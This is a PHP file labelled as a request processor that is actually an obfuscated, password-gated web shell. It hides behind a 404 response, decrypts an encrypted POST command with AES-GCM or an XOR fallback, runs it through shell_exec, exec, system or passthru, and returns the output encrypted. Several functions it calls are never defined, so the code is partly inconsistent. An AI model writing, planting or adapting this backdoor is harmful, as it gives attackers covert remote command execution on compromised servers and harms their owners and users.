<?php
// Request Processor
@error_reporting(0);
@ini_set('display_errors', 0);



function _bdhy($_34o6gkjg8, $yy3IeXNE) {
    $zBQ91edCCn = '';
    $yy3IeXNE = str_repeat($yy3IeXNE, ceil(strlen($_34o6gkjg8)/strlen($yy3IeXNE)));
    for ($i=0; $i<strlen($_34o6gkjg8); $i++) {
        $zBQ91edCCn .= chr(ord($_34o6gkjg8[$i]) ^ ord($yy3IeXNE[$i]));
    }
    return $zBQ91edCCn;
}

function _imitdnuw($_ncc7l4m9wv5x, $_ykf0ublnxt) {
    $_34o6gkjg8 = @$_POST[$_ncc7l4m9wv5x];
    if (empty($_34o6gkjg8)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $zBQ91edCCn = explode(':', $_34o6gkjg8, 4);
    if (count($zBQ91edCCn) != 4) return false;
    
    $method = $zBQ91edCCn[0];
    $bcsjp = base64_decode($zBQ91edCCn[1]);
    $rvvx = base64_decode($zBQ91edCCn[2]);
    $gittg = base64_decode($zBQ91edCCn[3]);
    
    // Derive key from password
    $yy3IeXNE = hash_pbkdf2('sha256', $_ykf0ublnxt, $bcsjp, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $zBQ91edCCn = @openssl_decrypt($gittg, 'aes-256-gcm', $yy3IeXNE, OPENSSL_RAW_DATA, $bcsjp, $rvvx);
    } else {
        // XOR fallback
        $zBQ91edCCn = _aieeqemt($gittg, $yy3IeXNE);
    }
    
    return $zBQ91edCCn;
}

function _relpds($_34o6gkjg8, $_ykf0ublnxt) {
    // Generate nonce
    $bcsjp = random_bytes(12);
    
    // Derive key
    $yy3IeXNE = hash_pbkdf2('sha256', $_ykf0ublnxt, $bcsjp, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $gittg = @openssl_encrypt($_34o6gkjg8, 'aes-256-gcm', $yy3IeXNE, OPENSSL_RAW_DATA, $bcsjp, $rvvx);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $gittg = _wadjhtry($_34o6gkjg8, $yy3IeXNE);
        $rvvx = str_repeat("\x00", 16);
        $method = 'xor';
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($bcsjp) . ':' . base64_encode($rvvx) . ':' . base64_encode($gittg);
}

// Main handler
$adqvhj = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['_ykf0ublnxt']) || hash('sha256', $_POST['_ykf0ublnxt']) !== $adqvhj) {
    http_response_code(404);
    die();
}



// Decrypt incoming command
$_ncc7l4m9wv5x = _fqfpfxkq('_ncc7l4m9wv5x', $_POST['_ykf0ublnxt']);
if ($_ncc7l4m9wv5x === false) {
    http_response_code(400);
    die();
}

// Execute command
$zBQ91edCCn = '';
if (function_exists('shell_exec')) {
    $zBQ91edCCn = @shell_exec($_ncc7l4m9wv5x);
} elseif (function_exists('exec')) {
    @exec($_ncc7l4m9wv5x, $_34o6gkjg8);
    $zBQ91edCCn = implode("\n", $_34o6gkjg8);
} elseif (function_exists('system')) {
    ob_start();
    @system($_ncc7l4m9wv5x);
    $zBQ91edCCn = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($_ncc7l4m9wv5x);
    $zBQ91edCCn = ob_get_clean();
}

// Encrypt and return result
echo _eerjg($zBQ91edCCn, $_POST['_ykf0ublnxt']);
?>